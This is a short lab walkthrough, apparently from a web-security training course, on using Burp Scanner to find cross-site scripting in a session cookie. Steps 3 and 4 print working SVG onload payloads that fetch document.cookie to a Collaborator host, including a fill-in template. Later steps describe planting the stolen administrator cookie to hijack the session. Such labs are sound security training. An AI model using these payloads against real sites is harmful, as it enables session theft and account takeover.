## Lab: Scanning non-standard data structures

### Goal
Steal administrator session cookie and login with them.

### Vulnerability
After logging in check `GET /my-account?id=wiener`. 

### Steps
1. Notice that `Cookie` header contains two `session` elements. From the second `session` value, select the word `wiener` and select **Scan selected insertion point** to send it to **Burp Scanner**
![alt text](image-5.png)
2. Go to Issues and review the proof-of-concept that **Burp Scanner** used with an exploit that exfiltrates the victim's cookies and send it to **Burp Repeater**
 ![alt text](image-6.png)
3. Review the URL encoded string
```js
'"><svg/onload=fetch`//2884turpuginoakpiy2m7g6da4gvkjg78xwombcz1\.oastify.com`>:WkTeX5wBjfpPph9YG2Ew6dJ70opZrNRk
```
4. Using the example below. Go to **Burp Collaborator** and copy the Collaborator server to clipboard.
```js
// Example
'"><svg/onload=fetch(`//YOUR-COLLABORATOR-PAYLOAD/${encodeURIComponent(document.cookie)}`)>:YOUR-SESSION-ID
```
```js 
'"><svg/onload%3dfetch(`//6t092cf9yhxgrazsl789lsu8tzzqnhj58\.oastify.com/${encodeURIComponent(document.cookie)}`)>%3aWkTeX5wBjfpPph9YG2Ew6dJ70opZrNRk
```
5. Encode it using `cmd`+`u` and send it using **Burp Repeater**
   ![alt text](image-7.png)
6. Poll Collaborator
   ![alt text](image-8.png)
7. Copy stolen cookie session into your Browser's cookies using dev tools panel
   ![alt text](image-9.png)
8. Refresh the page and see access to admin panel